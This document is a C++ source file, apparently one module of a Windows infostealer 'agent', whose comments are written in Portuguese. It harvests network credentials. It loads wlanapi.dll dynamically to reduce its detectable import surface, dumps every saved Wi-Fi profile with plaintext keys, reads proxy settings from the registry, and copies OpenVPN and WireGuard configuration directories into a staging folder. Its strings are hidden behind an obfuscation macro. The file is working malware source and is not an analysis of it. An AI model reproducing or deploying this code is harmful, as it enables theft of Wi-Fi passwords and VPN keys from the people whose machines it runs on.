#include "network_secrets.h"
#include "file_utils.h"

#include <windows.h>
#include <wlanapi.h>

#include <cstdlib>
#include <iterator>
#include <string>

// wlanapi sob demanda: o PE do agente nao importa wlanapi.dll (superficie).
namespace {
struct WlanApi {
    HMODULE mod = nullptr;
    decltype(&WlanOpenHandle) open = nullptr;
    decltype(&WlanEnumInterfaces) enumerate = nullptr;
    decltype(&WlanGetProfileList) list = nullptr;
    decltype(&WlanGetProfile) profile = nullptr;
    decltype(&WlanFreeMemory) free_mem = nullptr;
    decltype(&WlanCloseHandle) close = nullptr;
    bool ready() {
        if (open) return true;
        mod = LoadLibraryW(L"wlanapi.dll");
        if (!mod) return false;
        open = reinterpret_cast<decltype(open)>(GetProcAddress(mod, "WlanOpenHandle"));
        enumerate = reinterpret_cast<decltype(enumerate)>(GetProcAddress(mod, "WlanEnumInterfaces"));
        list = reinterpret_cast<decltype(list)>(GetProcAddress(mod, "WlanGetProfileList"));
        profile = reinterpret_cast<decltype(profile)>(GetProcAddress(mod, "WlanGetProfile"));
        free_mem = reinterpret_cast<decltype(free_mem)>(GetProcAddress(mod, "WlanFreeMemory"));
        close = reinterpret_cast<decltype(close)>(GetProcAddress(mod, "WlanCloseHandle"));
        return open && enumerate && list && profile && free_mem && close;
    }
};
WlanApi& wlan_api() {
    static WlanApi api;
    return api;
}
}  // namespace

namespace {

std::string clean(std::string value) {
    for (char& ch : value) {
        if (ch == '\r' || ch == '\n' || ch == '\t') ch = ' ';
    }
    return value;
}

std::wstring env(const wchar_t* name) {
    wchar_t value[32768] = {};
    const DWORD length =
        GetEnvironmentVariableW(name, value, std::size(value));
    return length > 0 && length < std::size(value)
        ? std::wstring(value, length)
        : std::wstring();
}

std::wstring registry_string(const wchar_t* subkey,
                             const wchar_t* value) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, subkey, 0, KEY_READ, &key) !=
        ERROR_SUCCESS) {
        return {};
    }
    wchar_t data[32768] = {};
    DWORD bytes = sizeof(data) - sizeof(wchar_t);
    DWORD type = 0;
    const LONG result = RegQueryValueExW(
        key, value, nullptr, &type, reinterpret_cast<BYTE*>(data),
        &bytes);
    RegCloseKey(key);
    if (result != ERROR_SUCCESS ||
        (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return {};
    }
    return data;
}

DWORD registry_dword(const wchar_t* subkey, const wchar_t* value) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, subkey, 0, KEY_READ, &key) !=
        ERROR_SUCCESS) {
        return 0;
    }
    DWORD data = 0;
    DWORD bytes = sizeof(data);
    DWORD type = 0;
    const LONG result = RegQueryValueExW(
        key, value, nullptr, &type, reinterpret_cast<BYTE*>(&data),
        &bytes);
    RegCloseKey(key);
    return result == ERROR_SUCCESS && type == REG_DWORD ? data : 0;
}

void collect_proxy(const std::wstring& out_dir,
                   NetworkSecretsStats& stats) {
    std::string output;
    const wchar_t* subkey =
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings";
    output += "ProxyEnable=" +
              std::to_string(registry_dword(subkey, L"ProxyEnable")) +
              "\r\n";
    output += "AutoDetect=" +
              std::to_string(registry_dword(subkey, L"AutoDetect")) +
              "\r\n";
    const wchar_t* values[] = {
        L"ProxyServer", L"ProxyOverride", L"AutoConfigURL"
    };
    for (const wchar_t* value : values) {
        const std::wstring data = registry_string(subkey, value);
        if (!data.empty()) {
            output += clean(narrow_utf8(value)) + "=" +
                      clean(narrow_utf8(data)) + "\r\n";
        }
    }
    stats.proxy_captured = write_utf8_file(
        join_path(join_path(out_dir, XOBFW(L"network")), L"proxy.txt"), output);
}

void copy_vpn_directory(const std::wstring& source,
                        const std::wstring& destination,
                        const std::wstring& label,
                        NetworkSecretsStats& stats) {
    if (!directory_exists(source)) return;
    const std::wstring target =
        join_path(join_path(destination, L"vpn"), label);
    stats.vpn_files += copy_directory(source, target);
}

}  // namespace

NetworkSecretsStats collect_network_secrets(
    const std::wstring& out_dir) {
    NetworkSecretsStats stats;
    const std::wstring network_dir = join_path(out_dir, XOBFW(L"network"));
    if (!ensure_directory(network_dir)) return stats;

    DWORD negotiated = 0;
    HANDLE client = nullptr;
    WlanApi& w = wlan_api();
    if (w.ready() && w.open(2, nullptr, &negotiated, &client) ==
        ERROR_SUCCESS) {
        PWLAN_INTERFACE_INFO_LIST interfaces = nullptr;
        if (w.enumerate(client, nullptr, &interfaces) ==
                ERROR_SUCCESS &&
            interfaces) {
            for (DWORD i = 0; i < interfaces->dwNumberOfItems; ++i) {
                PWLAN_INTERFACE_INFO info = &interfaces->InterfaceInfo[i];
                PWLAN_PROFILE_INFO_LIST profiles = nullptr;
                if (w.list(client, &info->InterfaceGuid, nullptr,
                                       &profiles) != ERROR_SUCCESS ||
                    !profiles) {
                    continue;
                }
                for (DWORD j = 0; j < profiles->dwNumberOfItems; ++j) {
                    PWLAN_PROFILE_INFO profile = &profiles->ProfileInfo[j];
                    DWORD flags = WLAN_PROFILE_GET_PLAINTEXT_KEY;
                    DWORD reason = 0;
                    LPWSTR xml = nullptr;
                    if (w.profile(
                            client, &info->InterfaceGuid,
                            profile->strProfileName, nullptr, &xml, &flags,
                            &reason) == ERROR_SUCCESS &&
                        xml) {
                        const std::wstring name =
                            L"wifi_" + std::to_wstring(stats.wifi_profiles + 1) +
                            L".xml";
                        write_utf8_file(join_path(network_dir, name),
                                        narrow_utf8(xml));
                        ++stats.wifi_profiles;
                        w.free_mem(xml);
                    }
                }
                w.free_mem(profiles);
            }
            w.free_mem(interfaces);
        }
        w.close(client, nullptr);
    }

    collect_proxy(out_dir, stats);

    const std::wstring program_files = env(L"ProgramFiles");
    const std::wstring program_files_x86 = env(L"ProgramFiles(x86)");
    const std::wstring program_data = env(L"ProgramData");
    const std::wstring appdata = env(L"APPDATA");
    const std::wstring profile = env(L"USERPROFILE");
    const std::wstring local = env(L"LOCALAPPDATA");
    const std::wstring vpn_destination = join_path(network_dir, L"vpn");

    struct VpnSource {
        const wchar_t* label;
        std::wstring path;
    };
    const VpnSource sources[] = {
        {L"OpenVPN_ProgramFiles",
         join_path(program_files, L"OpenVPN\\config")},
        {L"OpenVPN_ProgramFilesX86",
         join_path(program_files_x86, L"OpenVPN\\config")},
        {L"OpenVPN_ProgramData",
         join_path(program_data, L"OpenVPN\\config")},
        {L"OpenVPN_Roaming", join_path(appdata, L"OpenVPN")},
        {L"OpenVPN_Profile", join_path(profile, L"OpenVPN")},
        {L"WireGuard_ProgramFiles",
         join_path(program_files,
                   L"WireGuard\\Data\\Configurations")},
        {L"WireGuard_ProgramData",
         join_path(program_data, L"WireGuard\\Configurations")},
        {L"WireGuard_Local",
         join_path(local, L"WireGuard\\Configurations")}
    };
    for (const VpnSource& source : sources) {
        copy_vpn_directory(source.path, vpn_destination, source.label,
                           stats);
    }
    return stats;
}
